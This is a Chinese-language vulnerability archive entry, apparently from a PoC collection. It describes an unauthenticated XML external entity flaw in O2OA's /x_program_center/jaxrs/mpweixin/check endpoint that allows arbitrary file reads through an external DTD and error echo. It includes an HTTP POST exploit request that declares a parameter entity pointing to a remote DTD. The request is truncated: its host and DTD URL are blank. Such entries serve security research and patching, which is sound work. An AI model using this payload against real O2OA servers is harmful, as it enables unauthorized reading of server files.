---
title: o2oa /x_program_center/jaxrs/mpweixin/check XML 外部实体注入漏洞
cve: ''
severity: 高危
type: XML外部实体注入
vendor: zoneland
product: o2oa
published: '2026-01-23'
poc: Public
language: http
source: https://gobysec.net/updates#o2oa
biupoc_url: https://poc.biu.life/ti/ArinObfQDmLYEwHv1mGx5rBQIJtSRjJ7XVjsyU8kluvgb3gtGxvtN2Spm7zwN_H3QuJXs4-P8-gKjemN25CtEcHkxY_KSfDhme_cUOa0qbGkNEnY6RGux-aDzkV-KMoQxOxz
references:
- https://github.com/o2oa/o2oa/issues/192
- https://github.com/SourByte05/SourByte-Lab/issues/7
- https://radar.offseq.com/threat/cve-2026-2074-xml-external-entity-reference-in-o2o-1cb33d44
- https://www.sentinelone.com/vulnerability-database/cve-2026-2074/
- https://cve.imfht.com/detail/CVE-2026-2074?lang=en
- https://www.vicarius.io/vsociety/vulnerabilities/cve-2026-2074
- https://feedly.com/cve/CVE-2026-2074
---

# o2oa /x_program_center/jaxrs/mpweixin/check XML 外部实体注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ArinObfQDmLYEwHv1mGx5rBQIJtSRjJ7XVjsyU8kluvgb3gtGxvtN2Spm7zwN_H3QuJXs4-P8-gKjemN25CtEcHkxY_KSfDhme_cUOa0qbGkNEnY6RGux-aDzkV-KMoQxOxz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML外部实体注入
- **影响产品**：o2oa
- **收录日期**：2026-01-23
- **PoC 状态**：Public

## 描述

O2OA 平台 v6.1.0 至 v9.0.0 版本中，/x_program_center/jaxrs/mpweixin/check 接口存在 XML 实体注入（XXE）漏洞。由于 O2OA 使用的 Java XML 解析器对内部 DTD 实体嵌套进行了限制，攻击者可通过构造外部 DTD 的方式进行利用。攻击者无需登录即可创建并引用恶意 DTD 文件，通过参数实体嵌套触发 Java 解析器错误回显，从而实现任意文件读取。

## PoC

```http
POST /x_program_center/jaxrs/mpweixin/check?signature=1&timestamp=1&nonce=1&echostr=1 HTTP/1.1
Host: 
Content-Type: text/xml
Content-Length: 183
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

<?xml version="1.0" encoding="UTF-8"?>

<!DOCTYPE root [

	<!ENTITY % remote SYSTEM "http://.dtd">
```

独立文件：[`pocs/2026/2026_o2oa-x-program-center-jaxrs-mpweixin-check-xml-外部实体注入漏洞.http`](../../pocs/2026/2026_o2oa-x-program-center-jaxrs-mpweixin-check-xml-外部实体注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#o2oa
- https://github.com/o2oa/o2oa/issues/192
- https://github.com/SourByte05/SourByte-Lab/issues/7
- https://radar.offseq.com/threat/cve-2026-2074-xml-external-entity-reference-in-o2o-1cb33d44
- https://www.sentinelone.com/vulnerability-database/cve-2026-2074/
- https://cve.imfht.com/detail/CVE-2026-2074?lang=en
- https://www.vicarius.io/vsociety/vulnerabilities/cve-2026-2074
- https://feedly.com/cve/CVE-2026-2074
